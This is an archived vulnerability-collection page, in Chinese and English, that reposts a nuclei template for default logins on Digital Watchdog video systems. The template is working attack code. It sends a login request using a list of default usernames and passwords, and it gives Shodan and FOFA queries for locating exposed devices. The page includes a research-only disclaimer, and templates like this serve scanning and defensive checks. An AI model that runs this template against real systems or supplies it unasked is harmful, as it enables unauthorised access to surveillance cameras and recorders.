---
title: 'digital-watchdog-default-login: Digital Watchdog - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Digital Watchdog
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/digital-watchdog/digital-watchdog-default-login.yaml
biupoc_url: https://poc.biu.life/ti/4tOYwyeYmLVr3y48YAQ7agsc5nhjRxbyHdHmGLZ9IFnSlWt48miFKIfV6FwcAUR2M9QxjfKFH_rA4Iw7blCDBT_Y9RDbvJdu
references:
- https://digitalwatchdog.happyfox.com/kb/article/686-recorder-and-raid-default-login-list/
- https://support.digital-watchdog.com/hc/en-us/articles/43283735254036-Recorder-and-RAID-Default-Login-List
- https://support.digital-watchdog.com/hc/en-us/articles/43283723742612-DW-MEGApix-IP-Cameras-Default-Address-List
- https://digitalwatchdog.happyfox.com/kb/article/546-dw-megapix-ip-cameras-default-address-list/
- https://www.videoexpertsgroup.com/glossary/digital-watchdog-default-ip-username-password-port
- https://github.com/projectdiscovery/nuclei-templates/issues/9889
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/digital-watchdog/digital-watchdog-default-login.yaml
- https://securitycamcenter.com/dw-default-password/
- https://digitalwatchdog.happyfox.com/kb/article/540-dw-spectrum-accessing-the-web-client/
- https://support.digital-watchdog.com/hc/en-us/articles/43283505744276-Password-Recovery-DW-Blackjack-Spectrum
---

# digital-watchdog-default-login: Digital Watchdog - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4tOYwyeYmLVr3y48YAQ7agsc5nhjRxbyHdHmGLZ9IFnSlWt48miFKIfV6FwcAUR2M9QxjfKFH_rA4Iw7blCDBT_Y9RDbvJdu) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Digital Watchdog
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Digital Watchdog default login credentials were discovered.

## PoC

```yaml
id: digital-watchdog-default-login

info:
  name: Digital Watchdog - Default Login
  author: omranisecurity
  severity: high
  description: |
    Digital Watchdog default login credentials were discovered.
  reference:
    - https://digitalwatchdog.happyfox.com/kb/article/686-recorder-and-raid-default-login-list/
  metadata:
    verified: true
    max-request: 8
    shodan-query: "http.favicon.hash:868509217"
    fofa-query: "icon_hash=\"868509217\""
  tags: digital-watchdog,default-login,dw-Spectrum,vuln

http:
  - raw:
      - |
        POST /web/rest/v1/login/sessions HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{user}}","password":"{{pass}}","setCookie":true}

    attack: clusterbomb
    payloads:
      user:
        - admin
        - dwuser
      pass:
        - admin
        - admin1234
        - admin12345
        - Dw5pectrum

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(set_cookie, "x-runtime-guid=")'
          - 'contains(body, "token\":")'
          - 'status_code == 200'
        condition: and
# digest: 490a00463044022079bcc4d49e5725af3c4a56bb23af67d1cab930e7280ff23628542722908ecdbc02207ba0bc8ed9f8eb0cc3cb786b6078feeebd4491d83ea4144920c3daff06167864:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_digital-watchdog-default-login-digital-watchdog-default-login.yaml`](../../pocs/2025/2025_digital-watchdog-default-login-digital-watchdog-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/digital-watchdog/digital-watchdog-default-login.yaml
- https://digitalwatchdog.happyfox.com/kb/article/686-recorder-and-raid-default-login-list/
- https://support.digital-watchdog.com/hc/en-us/articles/43283735254036-Recorder-and-RAID-Default-Login-List
- https://support.digital-watchdog.com/hc/en-us/articles/43283723742612-DW-MEGApix-IP-Cameras-Default-Address-List
- https://digitalwatchdog.happyfox.com/kb/article/546-dw-megapix-ip-cameras-default-address-list/
- https://www.videoexpertsgroup.com/glossary/digital-watchdog-default-ip-username-password-port
- https://github.com/projectdiscovery/nuclei-templates/issues/9889
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/digital-watchdog/digital-watchdog-default-login.yaml
- https://securitycamcenter.com/dw-default-password/
- https://digitalwatchdog.happyfox.com/kb/article/540-dw-spectrum-accessing-the-web-client/
- https://support.digital-watchdog.com/hc/en-us/articles/43283505744276-Password-Recovery-DW-Blackjack-Spectrum
